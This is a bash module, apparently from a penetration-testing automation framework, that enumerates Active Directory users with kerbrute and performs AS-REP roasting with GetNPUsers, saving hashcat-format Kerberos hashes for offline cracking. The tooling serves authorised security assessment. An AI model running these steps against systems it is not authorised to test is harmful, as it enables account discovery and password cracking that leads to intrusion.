# shellcheck shell=bash
# ===== FASE 3c (cont.): Active Directory / Kerberos =========================
# Etapa 2: necesita el dominio y los usuarios que la etapa 1 (rpcclient null,
# enum4linux, LDAP rootDSE, ldapdomaindump) deja en 03_servicios/<ip>/otros/.
#
# Todas las pruebas son de SOLO LECTURA y NO envian contrasenas:
#   - kerbrute userenum distingue usuarios validos por el error del KDC
#     (PRINCIPAL_UNKNOWN vs PREAUTH_REQUIRED); no prueba claves.
#   - AS-REP roasting solicita el AS-REP de cuentas con "no requiere preauth"
#     y guarda el hash para descifrarlo OFFLINE.
# Ninguna incrementa el contador de intentos fallidos, asi que NO bloquean
# cuentas y corren aunque la fuerza de credenciales este desactivada (-B/-C).
# La evidencia queda en otros/ad_*.txt y report/resumen.py la resume.

# Dominio AD candidato: -D, LDAP rootDSE (dc=...) o enum4linux (Domain Name:).
_ad_domain() {  # dir_otros
  { [[ -n $VHOST_DOMAIN ]] && echo "$VHOST_DOMAIN"
    grep -oiP 'dc=\K[^,]+' "$1/ldap_rootdse.txt" 2>/dev/null | paste -sd.
    grep -oiP '(?<=Domain Name:)\s*\K\S+' "$1"/enum4linux*.txt 2>/dev/null
  } | grep -E '.' | head -1
}

# Lista de usuarios: semilla + descubiertos en la etapa 1. Uno por linea, sin
# duplicados ni dominio/host, solo nombres plausibles de cuenta.
_ad_userlist() {  # dir_otros archivo_destino
  local d=$1 out=$2
  { printf '%s\n' "${AD_USERS_SEED[@]}"
    grep -hoiP 'user:\[\K[^\]]+' "$d"/rpcclient_null.txt "$d"/enum4linux*.txt 2>/dev/null
    grep -hoiP '(?<=\\)\K[A-Za-z0-9._-]+(?=:)' "$d"/ldapdomaindump/*.grep 2>/dev/null
    grep -hoiP 'sAMAccountName:\s*\K\S+' "$d"/ldap_anon.txt 2>/dev/null
  } | tr -d '\r' | sed 's/@.*//' | grep -E '^[A-Za-z0-9._-]{1,64}$' \
    | awk '{print tolower($0)}' | sort -u > "$out"
  [[ -s $out ]]
}

otros_ad() {  # Active Directory / Kerberos (puerto 88)
  local ip=$1 tcp=$2 d=$4 dom
  local ul="$d/ad_userlist.txt"
  has_port "$tcp" 88 || return 1
  [[ -n $KERBRUTE || -n $GETNPUSERS ]] || return 1
  dom=$(_ad_domain "$d")
  [[ -n $dom ]] || { warn "[$ip] AD: puerto 88 abierto pero sin dominio conocido (usa -D dominio.local)"; return 1; }
  _ad_userlist "$d" "$ul" || return 1
  pool_wait 4
  { # 1) Validacion de usuarios por Kerberos (sin claves)
    if [[ -n $KERBRUTE ]]; then
      run_step "[$ip] kerbrute userenum ($dom)" "$d/ad_kerbrute.txt" timeout 300 \
        "$KERBRUTE" userenum --dc "$ip" -d "$dom" -o "$d/ad_kerbrute_raw.txt" "$ul"
    fi
    # 2) AS-REP roasting: hashes de cuentas sin preautenticacion (crackeo offline)
    if [[ -n $GETNPUSERS ]]; then
      run_step "[$ip] AS-REP roast ($dom)" "$d/ad_asrep.txt" timeout 240 \
        "$GETNPUSERS" "$dom/" -no-pass -usersfile "$ul" -dc-ip "$ip" \
        -format hashcat -outputfile "$d/ad_asrep_hashes.txt"
      if [[ -s $d/ad_asrep_hashes.txt ]]; then
        cred_record "$ip | AD $dom | AS-REP roasting: $(grep -c '^\$krb5asrep\$' "$d/ad_asrep_hashes.txt") hash(es) sin preauth -> ad_asrep_hashes.txt (crackear offline)"
      fi
    fi
  } &
}

OTROS_ETAPA2+=(otros_ad)
